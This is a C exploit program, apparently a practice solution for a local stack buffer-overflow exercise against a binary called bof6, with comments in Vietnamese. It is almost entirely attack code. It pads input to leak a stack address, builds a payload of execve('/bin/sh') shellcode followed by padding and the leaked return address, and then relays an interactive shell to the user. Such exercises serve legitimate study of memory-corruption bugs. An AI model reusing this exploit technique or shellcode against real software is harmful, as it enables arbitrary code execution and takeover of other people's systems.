#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <sys/select.h>
#include <sys/types.h>
#include <signal.h>
#include <stdint.h>
#include <sys/wait.h>

#define RESET   "\033[0m"
#define YELLOW     "\033[33m"
#define GREEN 	"\033[92m"

int main(void){
	printf("\n\n=====================================\n");
	unsigned char shellcode[]={"\x48\xbb\x2f\x62\x69\x6e\x2f\x73\x68\x00\x53\x48\x89\xe7\x48\x31\xf6\x48\x31\xd2\x48\xc7\xc0\x3b\x00\x00\x00\x0f\x05"};

	int offset = 0x50;
	int pipe_to_child[2];
	int pipe_to_parent[2];

	pipe(pipe_to_child);
	pipe(pipe_to_parent);

	pid_t process = fork();
	printf("[+] Process %d has been created\n", process);

	if(process == 0){
		//child
		close(pipe_to_child[1]);
		close(pipe_to_parent[0]);

		dup2(pipe_to_child[0], 0);
		dup2(pipe_to_parent[1], 1);

		close(pipe_to_child[0]);
		close(pipe_to_parent[1]);

		//raise(SIGSTOP);		 //debug

		execl("./bof6", "./bof6", (char*)NULL);
	}

	close(pipe_to_child[0]);
	close(pipe_to_parent[1]);

	printf("[*] PID process: %d\n", process);

	//đọc và tự động điền tham số vào.
	char tmp[1024]; int n;
	while(1){
		n = read(pipe_to_parent[0], tmp, sizeof(tmp) - 1);
		if(n < 0){perror("[ERR] Failed reading: "); break;}
		tmp[n] = 0;
		if(strstr(tmp, "> ") != NULL) break;
	}
	n = write(pipe_to_child[1], "1\n", 2);
	if(n < 0){perror("[ERR] Failed sent argument 1 into the target program: "); return -1;}
	printf(GREEN "[+] Send '1' into the program target sucessfully\n" RESET);

	//khởi tạo padding 'A'
	char buf[0x50+27]; // dọn luôn output của chương trình "What's your name?\n> Hello"
	memset(buf, 'A', offset);

	n = write(pipe_to_child[1], buf, offset);
	if(n < 0){perror("[ERR] Failed sent padding 'A' into the target program: "); return -1;}
	printf(GREEN "[+] Sent %d byte 'A' into the program target sucessfully\n" RESET, offset);

	//đọc dọn dẹp 0x50 byte 'A'
	int total = 0;
	while(total < offset){
		n = read(pipe_to_parent[0], buf + total, sizeof(buf) - total - 1); //Bài học: khi read() đã đọc ký tự trong ống, nó sẽ không còn trong đấy nữa vì đã được đọc sang bộ đệm tạm. Giống máy hút.
		if(n <= 0) break;
		total += n;
	}

	printf(YELLOW "[+] Information (n = %d, total = %d) of buffer after clean the pipe_to_parent: " RESET "'{", n,total);
	for(int a = 0; a < total; a++){
		printf("%c",buf[a]);
	}
	printf("'}\n");

	//đọc 6byte
	uint64_t byte_leak[8] = {0};
	n = read(pipe_to_parent[0], byte_leak, 6);
	if(n != 6){fprintf(stderr, "\n[ERR] Ko doc du 6 byte\n"); return -1;}

	//little endian lại thành một địa chỉ hoàn chỉnh của ngăn xếp.
	uint64_t stack_leak[8];
	memcpy(&stack_leak, byte_leak, 6);
	*stack_leak -= 0x220; // target = leak - 0x220
	printf("[+] Stack leaked = 0x%lx, the text transmit: %s\n", stack_leak, stack_leak);

	//khởi tạo tải trọng khai thác
	char payload[1000];
	int offset_padding = 536-16;
	int off = 0;
	
	printf("[+] offset_padding = %d, sizeof shellcode = %d\n",offset_padding, sizeof(shellcode));
	memcpy(payload, shellcode, sizeof(shellcode)); // shellcode
	off += sizeof(shellcode);

	memset(payload + sizeof(shellcode), 0, offset_padding); //padding 0
	off += offset_padding;

	memcpy(payload + offset_padding, &stack_leak, 8); //địa chỉ stack leak.
	off += 8;

	printf(YELLOW "[+] Payload has been created: " RESET, payload);
	for(int i = 0; i < off; i++){
		printf("%c",payload[i]);
	}
	printf("\n");

	//đọc và ghi tham số thứ 2
	while(1){
		n = read(pipe_to_parent[0], tmp, sizeof(tmp) - 1);
		if(n < 0){perror("[ERR] Failed reading: "); break;}
		tmp[n] = 0;
		if(strstr(tmp, "> ") != NULL) break;
	}

	n = write(pipe_to_child[1], "2\n", 2);
	if(n < 0){perror("[ERR] Failed sent argument 2 into the target program: "); return -1;}
	printf(GREEN "[+] Sent argument 2 into the target program sucessfully\n" RESET);

	//gửi payload
	n = write(pipe_to_child[1], payload, off);
	if(n < 0){perror("[ERR] Failed sent payload into the target program: "); return -1;}
	printf(GREEN "[+] Sent payload into the target program sucessfully\n" RESET);

	printf("\n=====================================\n\n");

	//Điều khiển hai chiều

	fd_set fds;
	char temp2[1000];

	while(1){
		FD_ZERO(&fds);
		FD_SET(0, &fds);
		FD_SET(pipe_to_parent[0], &fds);
		if(select(pipe_to_parent[0] + 1, &fds, NULL, NULL, NULL) < 0)break;

		if(FD_ISSET(0, &fds)){
			n = read(0,temp2, sizeof(temp2));
			if(n < 0)break;
			write(pipe_to_child[1], temp2, n);
		}
		if(FD_ISSET(pipe_to_parent[0], &fds)){
			n = read(pipe_to_parent[0], temp2, sizeof(temp2));
			if(n < 0)break;
			write(1, temp2, n);
		}
	}

	close(pipe_to_child[1]);
	close(pipe_to_parent[0]);
	waitpid(process, NULL, 0); //nếu debug thì đây là quan trọng, nếu không thu hồi thì sẽ gây SIGHUP trên GDB

	return 0;
}